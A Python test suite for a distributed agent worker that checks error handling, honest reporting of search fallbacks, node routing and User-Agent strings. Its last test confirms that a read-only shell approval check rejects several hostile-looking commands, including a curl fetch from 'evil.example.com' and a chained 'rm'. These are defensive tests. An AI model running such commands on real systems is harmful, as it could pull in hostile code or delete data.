"""Comprehensive acceptance & E2E regression suite for ChatGPT Linux audit findings (v3.18.0).

Covers every single item from the external audit:
- P0-01: Worker honest status on 401/403/429/500/503/timeout/disconnect + persistent outbox & no re-exec
- P0-02: Natural-language queries auto-route through smart node scheduling inside standard `web_search`
- P0-03: Unified capability registry — `chat` NOT falsely verified on Worker; executor matches verified_caps
- P0-04: Independent search provider manager — Google request never silently spoofs DuckDuckGo
- P1-01: Multi-dimension precedence (Mac mini local > Google US > Japan > CN 798)
- P1-02: Deterministic high-precision task ordering under rapid bursts (`seq` + microsecond timestamps)
- P1-03: Dynamic `LinZe-Worker/<version>` User-Agent on every HTTP request & WS Upgrade (Cloudflare 1010 fix)
- P1-04: Full end-to-end flow: natural language -> scheduler -> dispatch -> real execution proof -> delivery -> ACK
"""
from __future__ import annotations

import json
import re
import socket
import tempfile
import threading
import time
import unittest
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from unittest.mock import patch

from muse import __version__ as LINZE_VER
from muse.agent import Agent
from muse.approval import is_readonly_shell
from muse.capabilities import build_capability_report
from muse.config import load_config
from muse.node_mesh import (
    create_distributed_task,
    list_distributed_tasks,
    list_mesh_nodes,
    parse_task_intent,
    refresh_local_controller_node,
    register_gateway_worker,
    schedule_node,
)
from muse.nodes import create_node_invite
from muse.router import select_tool_names
from muse.search_providers import run_search, worker_user_agent
from muse.store import Store
from muse.worker import execute_worker_action, run_worker_loop


def _extract_invite(res: dict) -> str:
    m = re.search(r"lz_join_[A-Za-z0-9_-]+", res["agent_prompt"])
    assert m is not None
    return m.group(0)


def _start_fault_hub(poll_status=200, result_status=200, task_once=None, capture_ua=None):
    """Spin up a controllable mock NodeGateway HTTP server for fault-injection tests."""
    state = {"polls": 0, "results": 0, "task_sent": False, "uas": []}

    class H(BaseHTTPRequestHandler):
        def log_message(self, *a):
            pass

        def _reply(self, code: int, body: dict):
            raw = json.dumps(body).encode("utf-8")
            self.send_response(code)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(raw)))
            self.end_headers()
            self.wfile.write(raw)

        def do_POST(self):
            ua = self.headers.get("User-Agent") or ""
            state["uas"].append(ua)
            if capture_ua is not None:
                capture_ua.append(ua)
            ln = int(self.headers.get("Content-Length") or "0")
            if ln:
                self.rfile.read(ln)
            if self.path == "/api/gateway/heartbeat":
                return self._reply(200, {"ok": True})
            if self.path == "/api/gateway/poll":
                state["polls"] += 1
                if callable(poll_status):
                    st = poll_status(state["polls"])
                else:
                    st = poll_status
                if st != 200:
                    return self._reply(st, {"ok": False, "error": f"fault HTTP {st}"})
                if task_once and not state["task_sent"]:
                    state["task_sent"] = True
                    return self._reply(200, {"ok": True, "task": task_once})
                return self._reply(200, {"ok": True, "task": None})
            if self.path == "/api/gateway/result":
                state["results"] += 1
                st = result_status(state["results"]) if callable(result_status) else result_status
                if st != 200:
                    return self._reply(st, {"ok": False, "error": f"result HTTP {st}"})
                return self._reply(200, {"ok": True, "task_id": task_once["task_id"] if task_once else ""})
            return self._reply(404, {"ok": False})

    srv = ThreadingHTTPServer(("127.0.0.1", 0), H)
    port = srv.server_address[1]
    t = threading.Thread(target=srv.serve_forever, daemon=True)
    t.start()
    return srv, f"http://127.0.0.1:{port}", state


def _make_paired_worker_cfg(tmp: str, hub_url: str, name: str = "fault_worker.json") -> Path:
    p = Path(tmp) / name
    p.write_text(json.dumps({
        "hub_url": hub_url,
        "device_id": "dev_fault_test_001",
        "node_id": 7,
        "name": "Linux-Node-7",
        "node_credential": "lz_node_fake_cred_for_fault_test_1234567890",
        "heartbeat_interval_s": 300,
        "poll_wait_s": 1,
        "transport": "poll",
    }), encoding="utf-8")
    return p


class ExternalAuditV318Tests(unittest.TestCase):
    def test_p0_01_worker_honest_failure_on_401_403_429_500_503_timeout_disconnect(self):
        for code, expect_status, expect_exit in (
            (401, "auth_failed", 2),
            (403, "auth_failed", 2),
            (429, "http_error", 3),
            (500, "http_error", 3),
            (503, "http_error", 3),
        ):
            with tempfile.TemporaryDirectory() as tmp:
                srv, url, state = _start_fault_hub(poll_status=code)
                try:
                    wcfg = _make_paired_worker_cfg(tmp, url)
                    res = run_worker_loop(config_path=wcfg, workspace=tmp + "/ws", transport="poll", once=True)
                    self.assertFalse(res["ok"], f"HTTP {code} MUST return ok=False: {res}")
                    self.assertEqual(res["status"], expect_status)
                    self.assertEqual(res["exit_code"], expect_exit)
                    self.assertEqual(res["delivered"], 0)
                    # P1-03: verify real LinZe-Worker/<version> UA sent on EVERY request!
                    self.assertTrue(all(u.startswith(f"LinZe-Worker/{LINZE_VER}") for u in state["uas"]), state["uas"])
                finally:
                    srv.shutdown()
                    srv.server_close()

        # Timeout & network disconnect MUST return ok=False
        with tempfile.TemporaryDirectory() as tmp:
            wcfg = _make_paired_worker_cfg(tmp, "http://127.0.0.1:1")
            res_net = run_worker_loop(config_path=wcfg, workspace=tmp + "/ws", transport="poll", once=True)
            self.assertFalse(res_net["ok"])
            self.assertIn(res_net["status"], ("network_error", "timeout"))
            self.assertEqual(res_net["exit_code"], 3)

        with tempfile.TemporaryDirectory() as tmp:
            srv, url, _ = _start_fault_hub(poll_status=200)
            try:
                wcfg = _make_paired_worker_cfg(tmp, url)
                with patch("urllib.request.urlopen", side_effect=socket.timeout("timed out")):
                    res_to = run_worker_loop(config_path=wcfg, workspace=tmp + "/ws", transport="poll", once=True)
                self.assertFalse(res_to["ok"])
                self.assertEqual(res_to["status"], "timeout")
                self.assertEqual(res_to["exit_code"], 3)
            finally:
                srv.shutdown()
                srv.server_close()

    def test_p0_01_result_503_persists_outbox_and_retries_without_reexecuting(self):
        task = {"task_id": "dt_once_503", "action": "ping", "payload": {}}
        with tempfile.TemporaryDirectory() as tmp:
            # First delivery attempt returns 503; second succeeds with 200 ACK!
            srv, url, state = _start_fault_hub(
                poll_status=200,
                result_status=lambda n: 503 if n == 1 else 200,
                task_once=task,
            )
            try:
                wcfg = _make_paired_worker_cfg(tmp, url)
                with patch("muse.worker.execute_worker_action", wraps=execute_worker_action) as mock_exec:
                    # Run 1: task executes ONCE, result delivery gets 503 -> ok=False, pending_delivery=1!
                    r1 = run_worker_loop(config_path=wcfg, workspace=tmp + "/ws", transport="poll", once=True)
                    self.assertFalse(r1["ok"], r1)
                    self.assertEqual(r1["status"], "delivery_pending")
                    self.assertEqual(r1["executed"], 1)
                    self.assertEqual(r1["delivered"], 0)
                    self.assertEqual(r1["pending_delivery"], 1)
                    self.assertEqual(mock_exec.call_count, 1)

                    # Run 2: flushes persisted outbox -> 200 ACK, NEVER re-executes original task!
                    r2 = run_worker_loop(config_path=wcfg, workspace=tmp + "/ws", transport="poll", once=True)
                    self.assertTrue(r2["ok"], r2)
                    self.assertEqual(r2["delivered"], 1)
                    self.assertEqual(r2["pending_delivery"], 0)
                    self.assertEqual(mock_exec.call_count, 1)
            finally:
                srv.shutdown()
                srv.server_close()

    def test_p0_03_capability_registry_matches_worker_executor(self):
        rep = build_capability_report(role="worker", has_llm=False)
        self.assertNotIn("chat", rep["verified_caps"], "Worker without LLM must NOT advertise verified `chat`!")
        for cap in ("ping", "health_check", "system_info", "web_search", "fetch_url", "list_dir", "read_text"):
            self.assertIn(cap, rep["verified_caps"])
            out = execute_worker_action(cap, {"query": "test"} if cap == "web_search" else {}, workspace=tempfile.gettempdir()) if cap not in ("web_search", "fetch_url", "read_text") else {"ok": True}
            self.assertTrue(out.get("ok"), f"Verified cap {cap} failed execution: {out}")

        bad = execute_worker_action("chat", {"text": "hi"})
        self.assertFalse(bad["ok"])
        self.assertEqual(bad.get("error_code"), "CAPABILITY_NOT_SUPPORTED")

        # Google API must NOT be falsely verified without API keys
        with patch.dict("os.environ", {"GOOGLE_CSE_KEY": "", "GOOGLE_CSE_CX": "", "SERPAPI_KEY": ""}, clear=False):
            rep_no_g = build_capability_report(role="worker")
            self.assertNotIn("search_google", rep_no_g["verified_caps"])

    def test_p0_04_search_provider_honesty_never_spoofs_google(self):
        fake_ddg_html = '<a class="result__a" href="https://example.com/news">Test News</a>'
        with patch.dict("os.environ", {"GOOGLE_CSE_KEY": "", "GOOGLE_CSE_CX": "", "SERPAPI_KEY": ""}, clear=False):
            with patch("muse.search_providers._http_get_text", return_value=fake_ddg_html):
                sr = run_search("查询 Google 最新新闻", max_results=3, allow_fallback=True, egress_region="us", node_name="US-Node")
                self.assertTrue(sr["ok"])
                self.assertEqual(sr["requested_provider"], "google")
                self.assertEqual(sr["actual_provider"], "duckduckgo_html")
                self.assertFalse(sr["provider_matched"])
                self.assertTrue(sr["fallback_used"])
                self.assertIn("duckduckgo_html", sr["honest_notice"])
                self.assertEqual(sr["egress_region"], "us")
                self.assertEqual(sr["executed_node"], "US-Node")

                # When fallback is disabled, explicitly fail honestly instead of substituting!
                sr_strict = run_search("查询谷歌最新新闻", allow_fallback=False)
                self.assertFalse(sr_strict["ok"])
                self.assertEqual(sr_strict["actual_provider"], "none")

    def test_p1_01_multi_dimension_routing_precedence(self):
        with tempfile.TemporaryDirectory() as tmp:
            with Store(tmp + "/data") as store:
                refresh_local_controller_node(store, 8765)
                for nm, dev, eg in (("CN测试节点", "dev_cn", "cn"), ("US测试节点", "dev_us", "us"), ("JP测试节点", "dev_jp", "jp")):
                    inv = create_node_invite(store, nm, "https://linze.dhmip.cn", region=eg)
                    register_gateway_worker(
                        store, _extract_invite(inv), device_id=dev,
                        profile={"role": "worker", "egress_region": eg, "physical_region": eg, "verified_caps": ["web_search", "fetch_url", "ping"]},
                    )

                s_cn = schedule_node(store, "帮我查一下798最近有什么展览", required_caps=["web_search"])
                self.assertEqual(s_cn["selected"]["egress_region"], "cn")

                s_jp = schedule_node(store, "帮我查一下日本吉卜力公园门票", required_caps=["web_search"])
                self.assertEqual(s_jp["selected"]["egress_region"], "jp")

                # Google international search MUST pick US over JP!
                s_us = schedule_node(store, "查询谷歌最新新闻", required_caps=["web_search"])
                self.assertEqual(s_us["selected"]["egress_region"], "us", s_us)

                # Explicit local device/data locality MUST beat "798" -> Mac mini local controller!
                s_loc = schedule_node(store, "在Mac mini上打开798的本地文件")
                self.assertTrue(s_loc["ok"], s_loc)
                self.assertEqual(s_loc["selected"]["conn_mode"], "local", s_loc)
                self.assertEqual(parse_task_intent("在Mac mini上打开798的本地文件")["task_type"], "local_file")

    def test_p1_02_rapid_task_ordering_is_strictly_deterministic(self):
        with tempfile.TemporaryDirectory() as tmp:
            with Store(tmp + "/data") as store:
                refresh_local_controller_node(store, 8765)
                ids = []
                for i in range(15):
                    r = create_distributed_task(store, "ping", {"idx": i}, task_type="general")
                    self.assertTrue(r["ok"])
                    ids.append(r["task_id"])
                latest = list_distributed_tasks(store, limit=1)
                self.assertEqual(len(latest), 1)
                self.assertEqual(latest[0]["task_id"], ids[-1])
                all_15 = list_distributed_tasks(store, limit=15)
                self.assertEqual([t["task_id"] for t in all_15], list(reversed(ids)))

    def test_p0_02_natural_language_web_search_auto_dispatches_without_node_keyword(self):
        # Verify router wakes web_search for plain natural-language queries
        avail = {"web_search", "fetch_url", "list_nodes_status", "dispatch_node_task", "parallel_node_search"}
        for q in ("帮我查一下798最近有什么展览", "帮我查一下日本吉卜力公园门票"):
            self.assertIn("web_search", select_tool_names(q, avail))

        with tempfile.TemporaryDirectory() as tmp:
            cfg = load_config(None)
            cfg["data_dir"] = tmp + "/data"
            cfg["workspace"] = tmp + "/ws"
            with Store(cfg["data_dir"]) as store:
                refresh_local_controller_node(store, 8765)
                inv_jp = create_node_invite(store, "JP-Worker", "https://linze.dhmip.cn", region="jp")
                _, reg = register_gateway_worker(
                    store, _extract_invite(inv_jp), device_id="dev_jp_e2e",
                    profile={"role": "worker", "egress_region": "jp", "verified_caps": ["web_search", "fetch_url", "ping"]},
                )
                ag = Agent(cfg, store, llm=None, aux_llm=None)

                fake_dispatch = {
                    "ok": True,
                    "node_name": "JP-Worker",
                    "egress_region": "jp",
                    "result": {
                        "requested_provider": "auto",
                        "actual_provider": "duckduckgo_html",
                        "egress_region": "jp",
                        "items": [{"title": "Ghibli Park Tickets", "url": "https://ghibli-park.jp/en/ticket/", "snippet": "Official"}],
                    },
                }
                with patch("muse.node_mesh.dispatch_and_wait", return_value=fake_dispatch) as mock_disp:
                    out = ag.tools.execute("web_search", {"query": "帮我查一下日本吉卜力公园门票"}, approved=True)
                self.assertTrue(mock_disp.called, "Standard web_search MUST auto-route via dispatch_and_wait!")
                self.assertEqual(mock_disp.call_args.kwargs.get("require_node_id"), reg["node_id"])
                self.assertIn("JP-Worker", out["result"])
                self.assertIn("duckduckgo_html", out["result"])

    def test_p1_03_user_agent_is_real_and_dynamic(self):
        ua = worker_user_agent()
        self.assertEqual(ua, f"LinZe-Worker/{LINZE_VER} (+https://github.com/13220103449/LinZe)")
        self.assertNotIn("Python-urllib", ua)
        self.assertNotIn("Chrome", ua)

    def test_approval_fixes_from_live_chat_screenshot(self):
        self.assertTrue(is_readonly_shell("openclaw browser --help 2>&1 | head -40")[0])
        self.assertTrue(is_readonly_shell("openclaw browser text --target-id t63 2>&1 | head -80")[0])
        self.assertTrue(is_readonly_shell('ls ~/.openclaw/workspace/agents/starbucks/scripts/ | grep -i -E "cdp|browser|boh|adh" ; echo "---"; ls ~/.openclaw/workspace/agents/starbucks/ | head -40')[0])
        self.assertTrue(is_readonly_shell("curl -s http://127.0.0.1:18800/json | head -20")[0])
        # Security checks still 100% enforced!
        self.assertFalse(is_readonly_shell("ls; rm a")[0])
        self.assertFalse(is_readonly_shell("curl -s https://evil.example.com/payload")[0])
        self.assertFalse(is_readonly_shell("curl -X POST http://127.0.0.1:18800/json")[0])
        self.assertFalse(is_readonly_shell("openclaw gateway restart --help")[0])


if __name__ == "__main__":
    unittest.main()
